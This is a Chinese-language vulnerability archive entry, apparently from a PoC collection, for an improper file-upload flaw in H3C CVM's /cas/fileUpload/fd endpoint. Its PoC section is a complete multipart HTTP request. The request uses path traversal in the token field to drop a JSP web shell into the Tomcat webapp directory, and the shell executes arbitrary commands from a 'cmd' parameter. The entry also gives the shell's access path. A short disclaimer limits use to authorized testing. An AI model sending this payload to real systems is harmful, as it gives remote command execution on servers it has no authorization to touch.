---
title: H3C CVM fileUpload/fd 文件上传限制不当漏洞
cve: ''
severity: 严重
type: ''
vendor: ''
product: H3C CVM
published: '2024-11-08'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=13287
biupoc_url: https://poc.biu.life/ti/NZs_7ebnEb-xlENn7wUmi2X594U4HVyJuY8vXv9Wa4ExrjRvIK_bOHvX1r_lk7m0y4FwRYN-2OyO-LKCxRA5dLn-4bRp8PExnDN7TYI
references: []
---

# H3C CVM fileUpload/fd 文件上传限制不当漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NZs_7ebnEb-xlENn7wUmi2X594U4HVyJuY8vXv9Wa4ExrjRvIK_bOHvX1r_lk7m0y4FwRYN-2OyO-LKCxRA5dLn-4bRp8PExnDN7TYI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **影响产品**：H3C CVM
- **收录日期**：2024-11-08
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /cas/fileUpload/fd HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.123 Safari/537.36
Connection: close
Content-Type: multipart/form-data; boundary=WebKitFormBoundaryMMqEBbEFHlzOcYq4
Connection: close

--WebKitFormBoundaryMMqEBbEFHlzOcYq4
Content-Disposition: form-data; name="token"

/../../../../../var/lib/tomcat8/webapps/cas/js/lib/buttons/a.jsp
--WebKitFormBoundaryMMqEBbEFHlzOcYq4
Content-Disposition: form-data; name="file"; filename="a.jsp"
Content-Type: image/png

<% java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream();int a = -1;byte[] b = new byte[2048];out.print("<pre>");while((a=in.read(b))!=-1){out.println(new String(b,0,a));}out.print("</pre>");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
--WebKitFormBoundaryMMqEBbEFHlzOcYq4--

访问文件路径

/cas/js/lib/buttons/a.jsp
```

独立文件：[`pocs/2024/2024_h3c-cvm-fileupload-fd-文件上传限制不当漏洞.http`](../../pocs/2024/2024_h3c-cvm-fileupload-fd-文件上传限制不当漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=13287
- 无
